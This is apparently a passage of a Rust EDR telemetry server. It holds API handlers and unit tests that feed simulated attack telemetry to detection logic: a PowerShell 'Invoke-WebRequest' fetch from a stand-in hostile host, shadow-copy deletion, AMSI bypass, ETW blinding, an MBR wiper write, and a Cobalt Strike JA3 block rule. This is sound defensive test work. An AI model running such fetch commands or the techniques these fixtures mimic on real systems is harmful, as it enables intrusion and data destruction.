/// Handler for GET /api/v1/edr/telemetry/events
pub async fn handle_get_edr_events(
    State(app): State<Arc<AppState>>,
    Query(query): Query<EdrEventsQuery>,
) -> axum::response::Response {
    let limit = query.limit.unwrap_or(200).min(5000);
    let store = Arc::clone(&app.edr_telemetry);
    let et = query.event_type;
    let mach = query.machine_id;
    let sysops = query.sysops.unwrap_or(false);
    let q = query.q;
    match tokio::task::spawn_blocking(move || {
        store.get_edr_events(limit, et.as_deref(), mach.as_deref(), sysops, q.as_deref())
    })
    .await
    {
        Ok(items) => Json(serde_json::json!({
            "total": items.len(),
            "events": items
        }))
        .into_response(),
        Err(e) => (axum::http::StatusCode::INTERNAL_SERVER_ERROR, e.to_string()).into_response(),
    }
}

/// Handler for GET /api/v1/edr/telemetry/events/export (streaming lossless NDJSON download).
pub async fn handle_export_edr_events(
    State(app): State<Arc<AppState>>,
    Query(query): Query<EdrEventsExportQuery>,
) -> axum::response::Response {
    let store = Arc::clone(&app.edr_telemetry);
    let et = query.event_type.filter(|s| !s.trim().is_empty());
    let mach = query.machine_id.filter(|s| !s.trim().is_empty());
    let q = query.q.filter(|s| !s.trim().is_empty());
    let limit = query.limit.filter(|&n| n > 0);
    let gzip = query.gzip.unwrap_or(false);
    let file_stem = match &mach {
        Some(m) => format!("edr_events_{}", safe_export_suffix(m)),
        None => "edr_events".to_string(),
    };
    ndjson_stream_response(file_stem, gzip, move |w| {
        store
            .stream_export_edr_events_to(et.as_deref(), mach.as_deref(), q.as_deref(), limit, w)
            .map(|_| ())
    })
}

/// Handler for GET /api/v1/edr/telemetry/system-reports
pub async fn handle_get_system_reports(
    State(app): State<Arc<AppState>>,
    Query(query): Query<TelemetryQuery>,
) -> axum::response::Response {
    let limit = query.limit.unwrap_or(50).min(500);
    let store = Arc::clone(&app.edr_telemetry);
    match tokio::task::spawn_blocking(move || store.get_system_reports(limit)).await {
        Ok(items) => Json(serde_json::json!({
            "total": items.len(),
            "reports": items
        }))
        .into_response(),
        Err(e) => (axum::http::StatusCode::INTERNAL_SERVER_ERROR, e.to_string()).into_response(),
    }
}

/// Handler for GET /api/v1/edr/telemetry/killchain/export: streaming kill chain training
/// set as JSON lines (`train_kc_hybrid.py <file>` reads it). Supports `?machine=<id>`,
/// `?event_type=...`, `?q=...`, `?limit=...`, and `?gzip=true`.
pub async fn handle_export_killchain(
    State(app): State<Arc<AppState>>,
    Query(query): Query<KillchainExportQuery>,
) -> axum::response::Response {
    let store = Arc::clone(&app.edr_telemetry);
    if !store.has_db() {
        return (
            axum::http::StatusCode::SERVICE_UNAVAILABLE,
            "no EDR telemetry database",
        )
            .into_response();
    }
    let machine = query
        .machine
        .map(|m| m.trim().to_string())
        .filter(|m| !m.is_empty());
    let et = query.event_type.filter(|s| !s.trim().is_empty());
    let q = query.q.filter(|s| !s.trim().is_empty());
    let limit = query.limit.filter(|&n| n > 0);
    let gzip = query.gzip.unwrap_or(false);
    let file_stem = match &machine {
        Some(m) => format!("killchain_{}", safe_export_suffix(m)),
        None => "killchain_events".to_string(),
    };
    ndjson_stream_response(file_stem, gzip, move |w| {
        store
            .stream_export_killchain_to(machine.as_deref(), et.as_deref(), q.as_deref(), limit, w)
            .map(|_| ())
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn killchain_uploads_merge_by_key() {
        let p = std::env::temp_dir().join(format!("edr_db_{}_killchain.db", std::process::id()));
        let _ = std::fs::remove_file(&p);
        let store = EdrTelemetryStore::open(&p);
        let rec = |key: &str, count| KillchainRecord {
            key: key.into(),
            date: "20261114".into(),
            time: "01:02:03.004".into(),
            exe: "%systemroot%\\system32\\svchost.exe".into(),
            event: "LLE_FILE_MAP_READ".into(),
            details: " [File: C:\\x.dll]".into(),
            raw: serde_json::json!({"accessMask": 2}),
            count,
        };
        let first = KillchainBatch {
            machine_id: "m1".into(),
            records: vec![rec("00000000000000aa", 3), rec("not-a-key", 1)],
            counts: Default::default(),
        };
        assert_eq!(
            store.ingest_killchain(&first).unwrap(),
            (1, 0),
            "invalid keys are dropped"
        );
        let second = KillchainBatch {
            machine_id: "m2".into(),
            records: vec![rec("00000000000000aa", 2), rec("00000000000000bb", 1)],
            counts: [("00000000000000aa".to_string(), 5)].into(),
        };
        assert_eq!(store.ingest_killchain(&second).unwrap(), (1, 1));
        assert_eq!(store.killchain_totals(), (2, 3 + 2 + 5 + 1));
        let (body, n) = store.export_killchain(None).unwrap();
        assert_eq!(n, 2);
        let first_row: serde_json::Value =
            serde_json::from_str(std::str::from_utf8(&body).unwrap().lines().next().unwrap())
                .unwrap();
        assert_eq!(first_row["event"], "LLE_FILE_MAP_READ");
        assert_eq!(first_row["raw"]["accessMask"], 2);
        assert_eq!(first_row["machines"], 2, "seen on two machines");
        assert_eq!(first_row["machine_id"], "m1", "the first event is kept");

        // Per machine: m2 saw "aa" 2 + 5 times and "bb" once, m1 "aa" 3 times.
        let machines = store.killchain_machines().unwrap();
        let m2 = machines.iter().find(|m| m["machine_id"] == "m2").unwrap();
        assert_eq!(
            (m2["shapes"].as_u64(), m2["events"].as_u64()),
            (Some(2), Some(8))
        );
        let (body, n) = store.export_killchain(Some("m2")).unwrap();
        assert_eq!(n, 2);
        let rows: Vec<serde_json::Value> = std::str::from_utf8(&body)
            .unwrap()
            .lines()
            .map(|l| serde_json::from_str(l).unwrap())
            .collect();
        let aa = rows
            .iter()
            .find(|r| r["key"] == "00000000000000aa")
            .unwrap();
        assert_eq!(aa["count"], 7, "m2's own count");
        assert_eq!(aa["count_all"], 10);
        assert_eq!(aa["machine_id"], "m2");
        assert_eq!(store.export_killchain(Some("nobody")).unwrap().1, 0);
        drop(store);
        let _ = std::fs::remove_file(&p);
    }

    #[test]
    fn machine_endpoint_binds_ip_to_machine_id_and_persists() {
        let p = std::env::temp_dir().join(format!("edr_db_{}_machines.db", std::process::id()));
        let _ = std::fs::remove_file(&p);
        let store = EdrTelemetryStore::open(&p);
        store.record_machine_presence_versioned(
            "machine-abc",
            Some("203.0.113.5"),
            Some("192.168.1.20"),
            Some("workstation-01"),
            Some("40-dev"),
        );
        // A later report with no IP/hostname/version keeps the last known values.
        store.record_machine_presence("machine-abc", None, None, None);
        let rows = store.machines();
        assert_eq!(rows.len(), 1);
        assert_eq!(rows[0].machine_id, "machine-abc");
        assert_eq!(rows[0].ip, "203.0.113.5");
        assert_eq!(rows[0].local_ip, "192.168.1.20");
        assert_eq!(rows[0].hostname, "workstation-01");
        assert_eq!(rows[0].edr_version, "40-dev");
        assert!(store.machine_ip("machine-abc").contains("192.168.1.20"));
        assert_eq!(store.machine_ip("unknown"), "");
        drop(store);

        let reopened = EdrTelemetryStore::open(&p);
        let rows = reopened.machines();
        assert_eq!(rows.len(), 1);
        assert_eq!(rows[0].machine_id, "machine-abc");
        assert_eq!(rows[0].ip, "203.0.113.5");
        assert_eq!(rows[0].local_ip, "192.168.1.20");
        assert_eq!(rows[0].edr_version, "40-dev");
        drop(reopened);
        let _ = std::fs::remove_file(&p);
    }

    #[test]
    fn deferred_machine_load_merges_persisted_and_live_bindings() {
        let p = tmp_db("machine_merge");
        {
            let store = EdrTelemetryStore::open(&p);
            store.record_machine_presence_versioned(
                "machine-merge",
                Some("203.0.113.7"),
                Some("192.168.50.7"),
                Some("host-7"),
                Some("40-dev"),
            );
        }
        let store = EdrTelemetryStore::open_unwarmed(&p);
        // Live presence arrives before the persisted rows are loaded.
        store.record_machine_presence("machine-live", Some("198.51.100.9"), None, None);
        store.record_machine_presence("machine-merge", Some("203.0.113.8"), None, None);
        let rows = store.machines();
        assert_eq!(rows.len(), 2);
        let merged = rows
            .iter()
            .find(|m| m.machine_id == "machine-merge")
            .unwrap();
        assert_eq!(
            merged.ip, "203.0.113.8",
            "live IP wins over stored older IP"
        );
        assert_eq!(merged.local_ip, "192.168.50.7", "stored LAN IP is merged");
        assert_eq!(merged.hostname, "host-7", "stored hostname is merged");
        assert_eq!(merged.edr_version, "40-dev", "stored EDR version is merged");
        let live = rows
            .iter()
            .find(|m| m.machine_id == "machine-live")
            .unwrap();
        assert_eq!(live.ip, "198.51.100.9");
        assert!(store.machine_ip("machine-merge").contains("192.168.50.7"));
        drop(store);
        for ext in ["", "-wal", "-shm"] {
            let _ = std::fs::remove_file(format!("{}{ext}", p.display()));
        }
    }

    #[test]
    fn ingest_flows_binds_lan_ip_from_flow_source() {
        let p = std::env::temp_dir().join(format!("edr_db_{}_flow_machine.db", std::process::id()));
        let _ = std::fs::remove_file(&p);
        let store = EdrTelemetryStore::open(&p);
        let events = EventLog::new(false);
        let batch = NetworkFlowBatch {
            machine_id: "machine-flow".into(),
            flows: vec![NetworkFlowRecord {
                timestamp: 1,
                pid: 10,
                process_name: "chrome.exe".into(),
                src_ip: "10.0.0.42".into(),
                src_port: 51000,
                dst_ip: "1.1.1.1".into(),
                dst_port: 443,
                protocol: "TCP".into(),
                hostname: None,
                dns_query: None,
                url: None,
                http_method: None,
                ja3: None,
                ja3s: None,
            }],
        };
        let _ = ingest_flows(&store, &events, &batch);
        let rows = store.machines();
        assert_eq!(rows.len(), 1);
        assert_eq!(rows[0].machine_id, "machine-flow");
        assert_eq!(rows[0].local_ip, "10.0.0.42");
        drop(store);
        let _ = std::fs::remove_file(&p);
    }

    #[test]
    fn killchain_body_is_bounded() {
        assert!(killchain_body(b"{}", false).is_ok());
        assert!(killchain_body(b"not brotli", true).is_err());
    }

    fn report(
        source: &str,
        detection: &str,
        risk_score: f32,
        indicators: &[&str],
    ) -> BehaviorTelemetryPayload {
        BehaviorTelemetryPayload {
            machine_id: "m".to_string(),
            timestamp: 0,
            pid: 1,
            gid: 0,
            process_name: "p.exe".to_string(),
            exe_path: r"C:\p.exe".to_string(),
            command_line: String::new(),
            sha256: String::new(),
            parent_pid: None,
            parent_name: None,
            detection: detection.to_string(),
            source: source.to_string(),
            risk_score,
            indicators: indicators.iter().map(|s| s.to_string()).collect(),
            ops_summary: None,
            details: serde_json::Value::Null,
        }
    }

    #[test]
    fn sigma_matches_are_graded_by_their_level() {
        let sigma = |score| {
            report(
                "sigma_event_log",
                "Sigma.Some.Rule",
                score,
                &["Sigma Level: x"],
            )
        };
        // critical / high: malicious
        assert_eq!(behavior_severity(&sigma(1.0)), (true, true));
        assert_eq!(behavior_severity(&sigma(0.85)), (true, true));
        // medium / low: suspicious, not malicious
        assert_eq!(behavior_severity(&sigma(0.6)), (false, true));
        assert_eq!(behavior_severity(&sigma(0.3)), (false, true));
    }

    #[test]
    fn a_named_detection_from_any_other_source_is_malicious() {
        assert!(
            behavior_severity(&report(
                "openedr_detnotif",
                "MLE_GODMODE_ACTIVITY",
                1.0,
                &[]
            ))
            .0
        );
        // Even with a low score: the agent already acted on the verdict.
        assert!(behavior_severity(&report("ransomware", "Ransom.Generic", 0.1, &[])).0);
    }

    #[test]
    fn reports_without_a_detection_follow_the_score_and_the_indicators() {
        assert_eq!(
            behavior_severity(&report("generic", "", 0.1, &[])),
            (false, false)
        );
        assert_eq!(
            behavior_severity(&report("generic", "Clean", 0.1, &[])),
            (false, false)
        );
        assert_eq!(
            behavior_severity(&report("generic", "", 0.5, &[])),
            (false, true)
        );
        assert_eq!(
            behavior_severity(&report("generic", "", 0.1, &["x"])),
            (false, true)
        );
        assert_eq!(
            behavior_severity(&report("generic", "", 0.9, &[])),
            (true, true)
        );
    }

    fn tmp_db(name: &str) -> std::path::PathBuf {
        let p = std::env::temp_dir().join(format!("edr_db_{}_{name}.db", std::process::id()));
        for ext in ["", "-wal", "-shm"] {
            let _ = std::fs::remove_file(format!("{}{ext}", p.display()));
        }
        p
    }

    fn flow(dst_ip: &str) -> NetworkFlowRecord {
        NetworkFlowRecord {
            timestamp: 0,
            pid: 7,
            process_name: "Net.exe".to_string(),
            src_ip: "10.0.0.1".to_string(),
            src_port: 5000,
            dst_ip: dst_ip.to_string(),
            dst_port: 443,
            protocol: "TCP".to_string(),
            hostname: None,
            dns_query: None,
            url: None,
            http_method: None,
            ja3: None,
            ja3s: None,
        }
    }

    #[test]
    fn history_survives_a_restart_and_searches_past_the_memory_window() {
        let path = tmp_db("restart");
        {
            let store = EdrTelemetryStore::open(&path);
            let events = EventLog::new(false);
            let mut old = report("generic", "", 0.9, &[]);
            old.process_name = "OldDropper.exe".to_string();
            ingest_behavior(&store, &events, old);
            for _ in 0..MAX_STORED_BEHAVIORS {
                ingest_behavior(&store, &events, report("generic", "", 0.1, &[]));
            }
            store.add_flows("m", &[flow("1.2.3.4"), flow("5.6.7.8")]);
            store.add_threat(&ThreatReport {
                sha256: "ab".repeat(32),
                file_name: "x.exe".to_string(),
                original_path: r"C:\x.exe".to_string(),
                detection: "Trojan.X".to_string(),
                source: "edr".to_string(),
                pid: None,
                details: serde_json::Value::Null,
                machine_id: String::new(),
            });
            // The first behavior has left the memory window but a search still finds it.
            assert!(
                store
                    .inner
                    .read()
                    .unwrap()
                    .behaviors
                    .iter()
                    .all(|b| b.process_name != "OldDropper.exe")
            );
            let found = store.get_behaviors(10, None, Some("olddropper"));
            assert_eq!(found.len(), 1);
            assert_eq!(found[0].verdict, "malicious");
        }

        let store = EdrTelemetryStore::open(&path);
        let stats = store.get_stats();
        let total = MAX_STORED_BEHAVIORS as u64 + 1;
        assert_eq!(
            (
                stats.total_behaviors,
                stats.malicious_behaviors,
                stats.clean_behaviors,
                stats.total_flows,
                stats.total_threats
            ),
            (total, 1, total - 1, 2, 1)
        );
        assert_eq!(store.get_behaviors(5, None, None).len(), 5);
        assert_eq!(store.get_behaviors(5, Some("malicious"), None).len(), 1);
        let flows = store.get_flows(10, None);
        assert_eq!(
            flows.iter().map(|f| f.dst_ip.as_str()).collect::<Vec<_>>(),
            ["5.6.7.8", "1.2.3.4"]
        );
        assert_eq!(store.get_flows(10, Some("5.6.7")).len(), 1);
        assert_eq!(store.get_threats(10)[0].detection, "Trojan.X");

        // New records continue the ids after the stored ones.
        let before = store.get_behaviors(1, None, None)[0].id;
        store.add_behavior(report("generic", "", 0.1, &[]), "clean".to_string(), None);
        assert!(store.get_behaviors(1, None, None)[0].id > before);
    }

    #[test]
    fn ingest_counts_a_medium_sigma_match_as_suspicious() {
        let store = EdrTelemetryStore::new();
        let events = EventLog::new(false);
        let body = ingest_behavior(
            &store,
            &events,
            report(
                "sigma_event_log",
                "Sigma.Some.Rule",
                0.6,
                &["Sigma Level: medium"],
            ),
        );
        assert_eq!(body["verdict"], "suspicious");
        assert_eq!(body["need_sample"], false);
        let stats = store.get_stats();
        assert_eq!(
            (
                stats.malicious_behaviors,
                stats.suspicious_behaviors,
                stats.clean_behaviors
            ),
            (0, 1, 0)
        );
    }

    #[test]
    fn lossless_edr_events_and_system_reports_persist_and_search_without_dedupe() {
        let path = tmp_db("lossless_events");
        {
            let store = EdrTelemetryStore::open(&path);
            let events = EventLog::new(false);
            let dup = EdrEventRecord {
                timestamp: 1700000001,
                time_iso: "2026-11-25T10:00:01Z".to_string(),
                event_type: "LLE_FILE_CREATE".to_string(),
                pid: 4242,
                process_name: "notepad.exe".to_string(),
                exe_path: r"C:\Windows\System32\notepad.exe".to_string(),
                details: Some(r"[File: C:\Users\alice\doc.txt]".to_string()),
                raw: serde_json::json!({
                    "file": { "path": r"C:\Users\alice\doc.txt", "sha256": "deadbeef" },
                    "kernelStackSymbols": "ntoskrnl.exe!NtCreateFile+0x1"
                }),
            };
            let batch = EdrEventBatch {
                machine_id: "machine-1".to_string(),
                events: vec![
                    dup.clone(),
                    dup,
                    EdrEventRecord {
                        timestamp: 1700000002,
                        time_iso: "2026-11-25T10:00:02Z".to_string(),
                        event_type: "AGENT_START".to_string(),
                        pid: 100,
                        process_name: "edrsvc.exe".to_string(),
                        exe_path: r"C:\Program Files\HydraDragonAntivirus\OpenEDR\edrsvc.exe"
                            .to_string(),
                        details: Some("service started".to_string()),
                        raw: serde_json::json!({"version": "1.2"}),
                    },
                ],
            };
            let resp = ingest_edr_events(&store, &events, &batch);
            assert_eq!(resp["ingested"], 3);

            // NetworkFlowRecord carries dns_query, url, http_method cleanly
            let mut f = flow("93.184.216.34");
            f.dns_query = Some("example.org".to_string());
            f.url = Some("https://example.org/payload.exe".to_string());
            f.http_method = Some("GET".to_string());
            f.ja3 = Some("e7d705a3286e19ea42f587b344ee6865".to_string());
            f.ja3s = Some("ec74a5c51106f0419184d0dd08905735".to_string());
            store.add_flows("machine-1", &[f]);

            // Phase 2 raw event: ScriptBlock + PE Hashes
            let ps_ev = EdrEventRecord {
                timestamp: 1700000004,
                time_iso: "2026-11-25T10:00:04Z".to_string(),
                event_type: "SCRIPT_BLOCK_ACTIVITY".to_string(),
                pid: 888,
                process_name: "powershell.exe".to_string(),
                exe_path: r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe".to_string(),
                details: Some("ScriptBlockText=Invoke-WebRequest".to_string()),
                raw: serde_json::json!({
                    "ScriptBlockText": "Invoke-WebRequest https://evil.test/a.ps1",
                    "hashes": { "md5": "00112233445566778899aabbccddeeff", "imphash": "11223344556677889900aabbccddeeff" }
                }),
            };
            ingest_edr_events(
                &store,
                &events,
                &EdrEventBatch {
                    machine_id: "machine-1".to_string(),
                    events: vec![ps_ev],
                },
            );

            // ingest_system_report stores system_reports + AGENT_KEEPALIVE
            let sys_resp = ingest_system_report(
                &store,
                &events,
                &serde_json::json!({
                    "machine_id": "machine-1",
                    "timestamp": "2026-11-25T10:00:05Z",
                    "hostname": "WS-01",
                    "os_version": "Windows 11",
                    "monitored_processes_count": 42,
                    "rootkit_findings_count": 0,
                    "processes": []
                }),
            );
            assert_eq!(sys_resp["status"], "ok");
        }

        // Reopen DB and verify everything survived with exact totals
        let store = EdrTelemetryStore::open(&path);
        let stats = store.get_stats();
        assert_eq!(
            stats.total_events, 5,
            "2 duplicate LLE + AGENT_START + SCRIPT_BLOCK_ACTIVITY + AGENT_KEEPALIVE"
        );
        assert_eq!(stats.total_sysops, 2, "AGENT_START + AGENT_KEEPALIVE");
        assert_eq!(stats.total_system_reports, 1);

        let all = store.get_edr_events(20, None, None, false, None);
        assert_eq!(all.len(), 5);
        assert_eq!(
            store
                .get_edr_events(20, Some("LLE_FILE_CREATE"), None, false, None)
                .len(),
            2
        );
        assert_eq!(
            store
                .get_edr_events(
                    20,
                    Some("LLE_FILE_CREATE,SCRIPT_BLOCK_ACTIVITY"),
                    None,
                    false,
                    None
                )
                .len(),
            3
        );
        assert_eq!(store.get_edr_events(20, None, None, true, None).len(), 2);
        assert_eq!(
            store
                .get_edr_events(20, None, None, false, Some("deadbeef"))
                .len(),
            2
        );
        assert_eq!(
            store
                .get_edr_events(
                    20,
                    None,
                    None,
                    false,
                    Some("11223344556677889900aabbccddeeff")
                )
                .len(),
            1
        );
        assert_eq!(
            store
                .get_edr_events(20, None, None, false, Some("invoke-webrequest"))
                .len(),
            1
        );

        let (exported, n) = store.export_edr_events(None, Some("machine-1")).unwrap();
        assert_eq!(n, 5);
        assert_eq!(std::str::from_utf8(&exported).unwrap().lines().count(), 5);

        let flows = store.get_flows(10, Some("e7d705a3286e19ea42f587b344ee6865"));
        assert_eq!(flows.len(), 1);
        assert_eq!(flows[0].dns_query.as_deref(), Some("example.org"));
        assert_eq!(flows[0].http_method.as_deref(), Some("GET"));
        assert_eq!(
            flows[0].ja3s.as_deref(),
            Some("ec74a5c51106f0419184d0dd08905735")
        );

        let reports = store.get_system_reports(10);
        assert_eq!(reports.len(), 1);
        assert_eq!(reports[0].hostname, "WS-01");
        assert_eq!(reports[0].monitored_processes_count, 42);
    }

    #[test]
    fn graded_edr_telemetry_rule_respects_risk_score() {
        let med = report(
            "edr_telemetry_rule",
            "EDR.FileDownload.HighRiskMotwPayload",
            0.60,
            &["MITRE:T1566.002"],
        );
        assert_eq!(behavior_severity(&med), (false, true));

        let high = report(
            "edr_telemetry_rule",
            "EDR.NamedPipe.KnownMaliciousC2OrExploit",
            0.85,
            &["MITRE:T1071"],
        );
        assert_eq!(behavior_severity(&high), (true, true));

        let srv_crit = report(
            "server_telemetry_rule",
            "Server.EDR.ProcessTampering",
            1.00,
            &[],
        );
        assert_eq!(behavior_severity(&srv_crit), (true, true));
    }

    #[test]
    fn ingest_edr_events_promotes_sensor_alerts_without_hardcoded_raw_rules() {
        let store = EdrTelemetryStore::new();
        let events = EventLog::new(false);
        let batch = EdrEventBatch {
            machine_id: "machine-srv-rules".to_string(),
            events: vec![
                EdrEventRecord {
                    timestamp: 1700000100,
                    time_iso: "2026-11-26T00:00:00Z".to_string(),
                    event_type: "PROCESS_TAMPERING".to_string(),
                    pid: 5100,
                    process_name: "svchost.exe".to_string(),
                    exe_path: r"C:\Temp\svchost.exe".to_string(),
                    details: Some("Entrypoint mismatch".to_string()),
                    raw: serde_json::json!({
                        "technique": "process_hollowing",
                        "reason": "PE header mismatch",
                        "hashes": { "sha256": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" }
                    }),
                },
                EdrEventRecord {
                    timestamp: 1700000101,
                    time_iso: "2026-11-26T00:00:01Z".to_string(),
                    event_type: "SHADOW_COPY_DELETE".to_string(),
                    pid: 5101,
                    process_name: "vssadmin.exe".to_string(),
                    exe_path: r"C:\Windows\System32\vssadmin.exe".to_string(),
                    details: Some("Shadow copy ID {1} deleted".to_string()),
                    raw: serde_json::json!({}),
                },
                EdrEventRecord {
                    timestamp: 1700000102,
                    time_iso: "2026-11-26T00:00:02Z".to_string(),
                    event_type: "LLE_DRIVER_LOAD".to_string(),
                    pid: 4,
                    process_name: "System".to_string(),
                    exe_path: "System".to_string(),
                    details: None,
                    raw: serde_json::json!({
                        "file": { "rawPath": r"\SystemRoot\System32\drivers\iqvw64e.sys" }
                    }),
                },
                EdrEventRecord {
                    timestamp: 1700000103,
                    time_iso: "2026-11-26T00:00:03Z".to_string(),
                    event_type: "LLE_NAMED_PIPE_SERVER_CREATE".to_string(),
                    pid: 5102,
                    process_name: "beacon.exe".to_string(),
                    exe_path: r"C:\Temp\beacon.exe".to_string(),
                    details: None,
                    raw: serde_json::json!({
                        "file": { "rawPath": r"\Device\NamedPipe\msagent_4242" }
                    }),
                },
            ],
        };
        let resp = ingest_edr_events(&store, &events, &batch);
        assert_eq!(resp["ingested"], 4);

        let behaviors = store.get_behaviors(20, None, None);
        assert!(
            behaviors
                .iter()
                .any(|b| b.detection == "Server.EDR.ProcessTampering")
        );
        assert!(
            behaviors
                .iter()
                .any(|b| b.detection == "Server.EDR.ShadowCopyDeletion")
        );
        // Raw LLE_* events are evaluated in PTM (ptm.local.src), not hardcoded in Rust.
        assert!(!behaviors.iter().any(|b| b.pid == 4));
        assert!(!behaviors.iter().any(|b| b.pid == 5102));
    }

    #[test]
    fn ingest_flows_flags_malicious_ja3_and_ignores_benign_ja3() {
        let yaml = r#"
rules:
  - name: "TLS.CobaltStrike.MalleableC2"
    protocol: tcp
    action: block
    ja3_hashes:
      - "eb88d0b3e1961a0562f006e5ce2a0b87"
"#;
        let idx = crate::firewall_rules::build_index_from_yaml_str(yaml).unwrap();
        let store = EdrTelemetryStore::new();
        let events = EventLog::new(false);
        let mut malicious = flow("198.51.100.50");
        malicious.ja3 = Some("eb88d0b3e1961a0562f006e5ce2a0b87".to_string());
        let mut benign = flow("93.184.216.34");
        benign.ja3 = Some("0123456789abcdef0123456789abcdef".to_string());

        ingest_flows_with_lookup(
            &store,
            &events,
            &NetworkFlowBatch {
                machine_id: "machine-tls-rules".to_string(),
                flows: vec![malicious, benign],
            },
            |view| crate::firewall_rules::lookup_tls_fingerprint_in_index(&idx, view),
        );
        let behaviors = store.get_behaviors(20, None, None);
        assert_eq!(behaviors.len(), 1);
        assert_eq!(
            behaviors[0].detection,
            "Server.TLS.CobaltStrike.MalleableC2"
        );
        assert_eq!(behaviors[0].verdict, "malicious");
    }

    #[test]
    fn ingest_edr_events_flags_sanctum_detections_without_benign_etw_ti_fp() {
        let store = EdrTelemetryStore::new();
        let events = EventLog::new(false);
        let batch = EdrEventBatch {
            machine_id: "machine-sanctum-rules".to_string(),
            events: vec![
                EdrEventRecord {
                    timestamp: 1700000200,
                    time_iso: "2026-11-26T00:05:00Z".to_string(),
                    event_type: "SANCTUM_GHOST_HUNT".to_string(),
                    pid: 6200,
                    process_name: "loader.exe".to_string(),
                    exe_path: r"C:\Temp\loader.exe".to_string(),
                    details: None,
                    raw: serde_json::json!({
                        "syscall_name": "NtAllocateVirtualMemory",
                        "address": 140735275417600u64,
                        "hex_payload": "4c8bd1b818000000"
                    }),
                },
                EdrEventRecord {
                    timestamp: 1700000201,
                    time_iso: "2026-11-26T00:05:01Z".to_string(),
                    event_type: "SANCTUM_AMSI_BYPASS".to_string(),
                    pid: 6201,
                    process_name: "ps_bypass.exe".to_string(),
                    exe_path: r"C:\Temp\ps_bypass.exe".to_string(),
                    details: None,
                    raw: serde_json::json!({
                        "function_name": "AmsiScanBuffer",
                        "offending_address": 140711111111111u64
                    }),
                },
                EdrEventRecord {
                    timestamp: 1700000202,
                    time_iso: "2026-11-26T00:05:02Z".to_string(),
                    event_type: "LLE_DRIVER_LOAD".to_string(),
                    pid: 6202,
                    process_name: "dropper.exe".to_string(),
                    exe_path: r"C:\Temp\dropper.exe".to_string(),
                    details: None,
                    raw: serde_json::json!({
                        "subType": "HVCI_BLOCK",
                        "driver": {
                            "image": r"\SystemRoot\System32\drivers\iqvw64e.sys",
                            "action": "BLOCK"
                        }
                    }),
                },
                EdrEventRecord {
                    timestamp: 1700000203,
                    time_iso: "2026-11-26T00:05:03Z".to_string(),
                    event_type: "SANCTUM_ETW_BLINDING".to_string(),
                    pid: 6203,
                    process_name: "sanctum_ppl_runner.exe".to_string(),
                    exe_path: "sanctum_ppl_runner.exe".to_string(),
                    details: Some("ETW:TI session interrupted".to_string()),
                    raw: serde_json::json!({}),
                },
                EdrEventRecord {
                    timestamp: 1700000204,
                    time_iso: "2026-11-26T00:05:04Z".to_string(),
                    event_type: "SANCTUM_ETW_TI".to_string(),
                    pid: 6204,
                    process_name: "injector.exe".to_string(),
                    exe_path: r"C:\Temp\injector.exe".to_string(),
                    details: None,
                    raw: serde_json::json!({
                        "data": {
                            "EtwThreatIntelligence": {
                                "function": "NtAllocateVirtualMemory",
                                "event_name": "ALLOCVM_REMOTE",
                                "remote": true,
                                "suspicious": true
                            }
                        }
                    }),
                },
                EdrEventRecord {
                    timestamp: 1700000205,
                    time_iso: "2026-11-26T00:05:05Z".to_string(),
                    event_type: "SANCTUM_ETW_TI".to_string(),
                    pid: 6205,
                    process_name: "svchost.exe".to_string(),
                    exe_path: r"C:\Windows\System32\svchost.exe".to_string(),
                    details: None,
                    raw: serde_json::json!({
                        "data": {
                            "EtwThreatIntelligence": {
                                "function": "NtAllocateVirtualMemory",
                                "event_name": "ALLOCVM_LOCAL",
                                "remote": false,
                                "suspicious": false
                            }
                        }
                    }),
                },
                EdrEventRecord {
                    timestamp: 1700000206,
                    time_iso: "2026-11-26T00:05:06Z".to_string(),
                    event_type: "VSS_SHADOW_COPY_DELETED".to_string(),
                    pid: 6206,
                    process_name: "vssvc.exe".to_string(),
                    exe_path: r"C:\Windows\System32\vssvc.exe".to_string(),
                    details: Some("VolumeName=C:".to_string()),
                    raw: serde_json::json!({ "VolumeName": "C:" }),
                },
            ],
        };
        let resp = ingest_edr_events(&store, &events, &batch);
        assert_eq!(resp["ingested"], 7);

        let behaviors = store.get_behaviors(20, None, None);
        assert!(
            behaviors
                .iter()
                .any(|b| b.detection == "Server.Sanctum.DirectSyscallGhostHunt")
        );
        assert!(
            behaviors
                .iter()
                .any(|b| b.detection == "Server.Sanctum.AmsiBypass")
        );
        assert!(
            behaviors
                .iter()
                .any(|b| b.detection == "Server.Sanctum.HvciDriverBlocked")
        );
        assert!(
            behaviors
                .iter()
                .any(|b| b.detection == "Server.Sanctum.EtwTiBlinding")
        );
        assert!(
            behaviors
                .iter()
                .any(|b| b.detection == "Server.Sanctum.EtwThreatIntel")
        );
        assert!(
            behaviors
                .iter()
                .any(|b| b.pid == 6206 && b.detection == "Server.EDR.ShadowCopyDeletion")
        );
        assert!(
            !behaviors
                .iter()
                .any(|b| b.pid == 6205 && b.detection == "Server.Sanctum.EtwThreatIntel")
        );
    }

    #[test]
    fn ingest_edr_events_flags_mbrfilter_and_hypervisor_and_driver_tamper() {
        let store = EdrTelemetryStore::new();
        let events = EventLog::new(false);
        let batch = EdrEventBatch {
            machine_id: "machine-mbr-hv".to_string(),
            events: vec![
                EdrEventRecord {
                    timestamp: 1700000300,
                    time_iso: "2026-11-26T00:06:00Z".to_string(),
                    event_type: "MBR_SECTOR0_RAW_WRITE".to_string(),
                    pid: 7100,
                    process_name: "wiper.exe".to_string(),
                    exe_path: r"C:\Temp\wiper.exe".to_string(),
                    details: None,
                    raw: serde_json::json!({
                        "disk": r"\\.\PhysicalDrive0",
                        "sector": 0,
                        "mbrAlert": r"DISK:0|C:\Temp\wiper.exe"
                    }),
                },
                EdrEventRecord {
                    timestamp: 1700000301,
                    time_iso: "2026-11-26T00:06:01Z".to_string(),
                    event_type: "LLE_DISK_RAW_WRITE_ACCESS".to_string(),
                    pid: 7101,
                    process_name: "defrag.exe".to_string(),
                    exe_path: r"C:\Windows\System32\defrag.exe".to_string(),
                    details: None,
                    raw: serde_json::json!({ "path": r"\\.\PhysicalDrive0", "sector": 2048 }),
                },
                EdrEventRecord {
                    timestamp: 1700000302,
                    time_iso: "2026-11-26T00:06:02Z".to_string(),
                    event_type: "LLE_DEVICE_IOCTL".to_string(),
                    pid: 7102,
                    process_name: "rk_msr.exe".to_string(),
                    exe_path: r"C:\Temp\rk_msr.exe".to_string(),
                    details: None,
                    raw: serde_json::json!({
